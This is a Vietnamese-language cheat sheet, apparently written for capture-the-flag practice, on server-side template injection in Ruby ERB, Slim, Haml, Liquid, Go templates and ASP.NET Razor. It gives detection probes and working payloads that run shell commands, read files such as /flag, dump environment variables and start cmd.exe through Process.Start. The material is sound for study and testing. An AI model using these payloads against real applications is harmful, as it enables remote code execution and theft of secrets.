# SSTI trong Ruby, Go, ASP.NET và các engine khác

> **Đã chạy thử** phần Ruby ERB trên Ruby 4.0. Phần Go, ASP.NET Razor và Liquid chưa chạy thử, được đối chiếu từ PayloadsAllTheThings và HackTricks.

## Mục lục

- [Ruby: ERB](#ruby-erb)
- [Ruby: Slim, Haml, Liquid](#ruby-slim-haml-liquid)
- [Go: text/template và html/template](#go-texttemplate-và-htmltemplate)
- [ASP.NET Razor](#aspnet-razor)

## Ruby: ERB

ERB là template mặc định của Ruby on Rails và Sinatra. Bên trong `<%= %>` là mã Ruby đầy đủ.

Nhận diện: `<%= 7*7 %>` ra `49`, `<%= "a".upcase %>` ra `A`.

```text
<%= `id` %>
<%= %x(id) %>
<%= IO.popen('id').read %>
<%= File.read('/flag') %>
<%= Dir.entries('/').join(' ') %>
<%= ENV.to_h %>
```

- Dấu backtick và `%x()` là hai cách viết của cùng một việc: chạy lệnh và trả về kết quả dạng chuỗi.
- `<%= system('id') %>` chỉ in ra `true`: `system` chạy lệnh nhưng in kết quả ra màn hình của server chứ không trả về cho template. Hãy dùng backtick.
- `open('|id')` (chạy lệnh qua `Kernel#open`) **không còn chạy trên Ruby 4.0**, đã kiểm thử. Ruby 3.x trở về trước thì vẫn được.

## Ruby: Slim, Haml, Liquid

- **Slim, Haml**: chèn mã Ruby qua cú pháp `#{...}` trong chuỗi. Nhận diện bằng `#{7*7}`, rồi dùng các payload Ruby giống ERB: `` #{`id`} ``.
- **Liquid** (Shopify, Jekyll): được thiết kế an toàn, không chạy được mã Ruby. Nhận diện bằng `{{ 7 | times: 7 }}` ra `49`. Với Liquid, hãy tìm các biến được truyền vào template thay vì cố chạy lệnh.

## Go: text/template và html/template

Template của Go **không cho chạy mã tuỳ ý**. Bạn chỉ dùng được dữ liệu và các phương thức của đối tượng mà ứng dụng truyền vào. Dù vậy, như thế thường cũng đủ để lấy flag.

```text
{{.}}                     in toàn bộ dữ liệu được truyền vào
{{printf "%#v" .}}        in kèm tên các trường của struct
{{.Secret}}               đọc một trường cụ thể
{{.TenPhuongThuc "x"}}    gọi một phương thức công khai của đối tượng
```

Nhận diện: `{{7*7}}` gây lỗi (Go không có phép tính trong template), còn `{{.}}` in ra dữ liệu.

Điểm đáng chú ý là các framework web thường truyền cả **đối tượng ngữ cảnh** vào template. Ví dụ đối tượng context của Echo và Gin có phương thức `File` gửi một tệp về trình duyệt, nên `{{ .File "/flag" }}` có thể đọc được flag. Hãy dùng `{{printf "%#v" .}}` để xem đối tượng có những gì, rồi tìm phương thức hữu ích.

`html/template` chỉ khác `text/template` ở chỗ tự escape HTML khi in ra, nên nó chống XSS chứ không chống được kiểu lỗi này.

## ASP.NET Razor

Razor (ASP.NET MVC, Razor Pages) biên dịch thành C#, nên tính được biểu thức là gọi được mọi lớp của .NET.

Nhận diện: `@(7*7)` ra `49`.

```text
@System.IO.File.ReadAllText("C:\\flag.txt")
@System.Diagnostics.Process.Start("cmd.exe", "/c whoami > C:\\inetpub\\wwwroot\\o.txt")
```

`Process.Start` chỉ khởi chạy tiến trình, không trả về kết quả. Hãy chuyển kết quả ra tệp trong thư mục web như dòng thứ hai, hoặc gửi ra ngoài.
